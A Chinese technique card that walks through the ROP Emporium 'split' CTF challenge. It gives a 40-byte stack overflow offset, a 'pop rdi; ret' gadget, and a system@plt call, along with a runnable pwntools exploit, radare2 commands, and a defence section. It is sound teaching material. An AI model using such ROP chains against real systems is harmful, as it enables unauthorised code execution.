---
id: binary-pwn-rop-split-pop-rdi-ret-system-cat-flag
title: 64 位 NX 二进制 split：40 字节栈溢出 + pop rdi; ret 传 /bin/cat flag.txt 指针调用 system@plt 读 flag
type: scenario
domain: binary
path: binary/pwn/rop
technique: split-rop-pop-rdi-system
aliases:
- ROP Emporium split
- pop rdi; ret
- ret2plt system
- split x86_64
- /bin/cat flag.txt
- NX 绕过基础 ROP
tags:
- pwn
- stack-overflow
- rop
- nx
- no-pie
- pop-rdi
- ret2plt
- 64bit
- ctf
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-14'
updated: '2026-11-14'
verification:
  verified_by: verifier-V744
  verified_at: '2026-11-14T09:25:29+08:00'
  notes: 已对照原文与全部28图核对：split checksec（amd64/Partial RELRO/No canary/NX enabled/No PIE 0x400000，图23）、pwnme 中 lea rax,[rbp-0x20]+read(0,buf,0x60)（图21）、A*40 覆写 rbp 后崩溃（图20/22，偏移 32+8=40）、r2 找到 pop rdi;ret=0x4007c3（图26）、/bin/cat flag.txt=0x601060（图25）、system@plt=0x400560（图27）、payload A*40+p64(pop_rdi)+p64(str)+p64(system_plt) 实机输出 ROPE{a_placeholder_32byte_flag!}（图28）均一致。原文 exploit 代码有笔误（print 无括号、行错乱），卡片 PoC 为可运行的等价清理版。原文'R10'为笔误（实为 RCX），卡片未沿用。dedup_review 与 binary-pwn-rop-static-link-ret2system-sh 的区分理由成立（动态链接 system@plt+.data 现成字符串 vs 静态链接）；dup-scan.json 无涉及本卡 pair。
---

## 一句话结论

对开启 NX、关闭 PIE、无 canary 的 64 位程序（ROP Emporium 的 split），栈溢出覆盖返回地址后，用 `pop rdi; ret` gadget 把 .data 段中现成的 `/bin/cat flag.txt` 字符串地址装入 RDI，再跳 `system@plt`，即可在不执行栈上 shellcode 的前提下调用命令读取 flag。

## 原理

- **NX 封死 ret2shellcode**：NX 把栈等内存区域标记为不可执行，经典「跳进栈上 shellcode」的利用会失败；但程序自身的可执行段、导入函数跳板（PLT）仍然可用，攻击者可以把返回地址指向这些已有代码片段。
- **调用约定**：x86-64 System V ABI 下函数第一个参数通过 RDI 传递。ROP 用 `pop rdi; ret` 从栈上弹出一个值到 RDI，再 `ret` 到目标函数，等价于完成一次带一个参数的函数调用。
- **为什么不用泄露 libc**：目标关闭 PIE，`system@plt`、gadget 与字符串地址都是文件内固定地址；程序里已有 `usefulFunction` 调用 system（原文为 `system("/bin/ls")`），说明 system 的 PLT 表项可用；.data 段还存有 `/bin/cat flag.txt` 字符串，可直接拿来当参数，无需自己写入字符串或泄露 libc。
- **溢出点与偏移**：main 调用 pwnme；pwnme 中 `char buf[32]`（`lea rax,[rbp-0x20]`），然后 `read(0, buf, 0x60)` 允许写入 96 字节，远超 32 字节缓冲区。填充 32 字节缓冲区 + 8 字节保存的 RBP = 40 字节后即为返回地址。
- **ROP 链**：`A*40 + p64(pop_rdi; ret) + p64("/bin/cat flag.txt") + p64(system@plt)`。pwnme 的 `leave; ret` 返回后执行 gadget，把字符串地址装入 RDI，再 ret 到 system，system 内部执行 `cat`，输出 flag。
- 原文样本地址：pop rdi; ret = 0x004007c3，字符串 = 0x00601060，system@plt = 0x00400560；checksec 为 Partial RELRO、No canary、NX enabled、No PIE。

## 触发条件

- 64 位 ELF，栈溢出可覆盖保存的返回地址；NX 开启、无 canary、No PIE（或已泄露代码基址）。
- 二进制中存在 `pop rdi; ret` 一类 gadget，且 system（或其 PLT 跳板）可达。
- 有可控或现成的字符串可作 system 的参数（本例为 .data 中的 `/bin/cat flag.txt`）。
- 若 system 入口栈对齐不满足导致 movaps 崩溃，可在链中加一个单独的 `ret` 调整（本样本按原文地址直接成功）。

## 利用步骤

1. `checksec ./split`：确认 NX enabled、No canary、No PIE；`file` 确认 amd64。
2. 反汇编 main/pwnme 确认调用链与缓冲区：pwnme 中 `lea rax,[rbp-0x20]`、`mov edx,0x60`、`call read`；用递增输入确认偏移 40（32+8）。
3. 找三要素：在 `usefulFunction` 中确认 `call system` 得到 system@plt 地址；在 r2 的字符串/数据段找 `/bin/cat flag.txt` 地址；用 `/R pop rdi` 或 ROPgadget 找 `pop rdi; ret`。
4. 组 payload 并发送：`b'A'*40 + p64(pop_rdi) + p64(cmd_str) + p64(system_plt)`。
5. 切换到交互模式读取命令输出，得到 flag（原文脚本打印出 ROPE{a_placeholder_32byte_flag!}）。

## PoC

```python
from pwn import *

elf = ELF('./split')
pop_rdi   = 0x004007c3   # pop rdi ; ret
cmd_str   = 0x00601060   # "/bin/cat flag.txt"
system_plt = 0x00400560  # system@plt

payload  = b"A" * 40
payload += p64(pop_rdi)
payload += p64(cmd_str)
payload += p64(system_plt)

p = elf.process()
p.recvuntil(b">")
p.sendline(payload)
p.interactive()
```

定位 gadget 与字符串的命令（原文思路）：

```
r2 -q ./split
[0x004005b0]> aaa
[0x004005b0]> pdf @ sym.usefulFunction   # 确认 call sym.imp.system
[0x004005b0]> iz                          # 找 /bin/cat flag.txt 地址
[0x004005b0]> /R pop rdi                  # 找 pop rdi; ret
```

## 变体与关联

- 变体：静态链接场景中 system 与 /bin/sh 都在文件内，gadget 可能弹两个寄存器，需按 ABI 重新核算栈对齐（见 [[binary-pwn-rop-static-link-ret2system-sh]]）。
- 变体：没有 `pop rdi; ret` 时可用 ret2csu 或其它寄存器搬运 gadget；需要 libc 地址时改为 ret2libc（先泄露 GOT）。
- 关联卡片：[[binary-pwn-stack-suid-strcpy-ret2shellcode-nop-sled-root]]（无 NX 时的 shellcode 路线，与本卡构成 NX 前后两种基本利用方式）。

## 检测与防御

- 检测：栈溢出导致的异常返回地址指向 .plt/.text 中的 gadget；短时间大量触发崩溃；进程执行非预期命令。
- 防御：编译启用 stack canary、PIE、Full RELRO、FORTIFY；保持 NX；对输入使用有界读取；对敏感挑战/服务做 seccomp 限制可用系统调用。
